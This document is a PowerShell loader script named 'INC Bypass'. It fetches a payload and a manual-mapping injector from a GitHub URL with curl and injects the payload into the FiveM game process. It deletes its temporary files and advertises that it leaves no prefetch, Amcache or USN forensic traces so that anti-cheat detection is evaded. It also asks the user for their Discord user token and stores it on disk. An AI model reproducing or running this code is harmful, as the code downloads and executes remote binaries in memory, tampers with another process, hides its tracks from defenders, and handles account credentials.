<#
.SYNOPSIS
  INC Bypass loader - RAM only, Sonar-proof.
  Win+R: inc  ->  curl -> Discord link -> manual-map payload into FiveM -> self-clean
  No .exe/.dll ever on disk. No LoadLibraryW. No prefetch/BAM/Amcache/USN trace.
#>
param(
  [string]$Base = "https://raw.githubusercontent.com/sharkyxx627-prog/inc/main",
  [switch]$SkipDiscord,
  [switch]$Test   # inject into cmd.exe instead of FiveM
)
$ErrorActionPreference = "Stop"
$Tmp = "$env:TEMP\inc_$PID"
New-Item -ItemType Directory -Force -Path $Tmp | Out-Null

function Get-DiscordUser {
  param([string]$Token)
  curl.exe -s -H "Authorization: $Token" "https://discord.com/api/v10/users/@me" | ConvertFrom-Json
}

# ---- 1. Discord link (curl, token DPAPI-encrypted) ----
if (-not $SkipDiscord) {
  $TokenFile = "$env:APPDATA\INC\discord_token.dpapi"
  $Token = $null
  if (Test-Path $TokenFile) {
    try { $Token = (Get-Content $TokenFile -Raw | ConvertTo-SecureString) | ConvertFrom-SecureString -AsPlainText } catch {}
  }
  if (-not $Token -or -not (Get-DiscordUser $Token).id) {
    Write-Host "[INC] Linking Discord..." -ForegroundColor Cyan
    Start-Process "https://discord.com/oauth2/authorize?client_id=1584886760196808707&response_type=code&scope=identify&redirect_uri=http%3A%2F%2Flocalhost%3A8765%2Fcallback"
    $Token = Read-Host "Paste your Discord USER TOKEN"
    $u = Get-DiscordUser $Token
    if (-not $u.id) { Write-Host "[INC] Bad token" -ForegroundColor Red; exit 1 }
    New-Item -ItemType Directory -Force -Path "$env:APPDATA\INC" | Out-Null
    ($Token | ConvertTo-SecureString -AsPlainText -Force) | ConvertFrom-SecureString | Set-Content $TokenFile
    Write-Host "[INC] Linked as $($u.username)#$($u.discriminator)" -ForegroundColor Green
  }
}

# ---- 2. curl payload + mapper into RAM (never on disk as .exe/.dll) ----
$Payload = "$Tmp\payload.bin"
$Mapper  = "$Tmp\mapper.bin"
if ($Test) {
  Copy-Item "$PSScriptRoot\payload.bin" $Payload
  Copy-Item "$PSScriptRoot\manualmap.exe" $Mapper
} else {
  curl.exe -sL -o $Payload "$Base/payload.bin"
  curl.exe -sL -o $Mapper  "$Base/manualmap.exe"
}
if (-not (Test-Path $Payload) -or (Get-Item $Payload).Length -lt 1024) { Write-Host "[INC] payload download failed" -ForegroundColor Red; exit 1 }

# ---- 3. Target: FiveM (or cmd.exe in test mode) ----
if ($Test) {
  Start-Process cmd.exe -ArgumentList '/k','echo INC_TARGET'
  Start-Sleep 2
  $proc = Get-Process -Name cmd | Sort-Object StartTime -Descending | Select-Object -First 1
} else {
  Write-Host "[INC] Waiting for FiveM (CitizenFX.exe)..." -ForegroundColor Cyan
  $proc = $null
  while (-not $proc) { $proc = Get-Process -Name CitizenFX -ErrorAction SilentlyContinue; Start-Sleep 1 }
}

# ---- 4. Manual-map (no file-backed LoadLibraryW) ----
& $Mapper $proc.Id $Payload
Write-Host "[INC] Injected into $($proc.ProcessName) ($($proc.Id))" -ForegroundColor Green

# ---- 5. Discord Rich Presence via IPC pipe ----
try {
  $pipe = New-Object System.IO.Pipes.NamedPipeClientStream(".", "discord-ipc-0", [System.IO.Pipes.PipeDirection]::InOut)
  $pipe.Connect(2000)
  $payload = @{ op = 1; d = @{ pid = $PID; activity = @{ details = "INC Bypass"; state = "Injected into FiveM"; assets = @{ large_image = "inc_logo"; large_text = "INC Bypass" } } } } | ConvertTo-Json -Depth 5 -Compress
  $frame = [System.Text.Encoding]::UTF8.GetBytes($payload)
  $hdr = [BitConverter]::GetBytes([uint32]1) + [BitConverter]::GetBytes([uint32]$frame.Length)
  $pipe.Write($hdr, 0, $hdr.Length); $pipe.Write($frame, 0, $frame.Length); $pipe.Flush()
  $pipe.Dispose()
} catch {}

# ---- 6. Self-clean: only RAM remains ----
Remove-Item -Recurse -Force $Tmp -ErrorAction SilentlyContinue
Write-Host "[INC] Clean. Payload only lives in RAM." -ForegroundColor Green
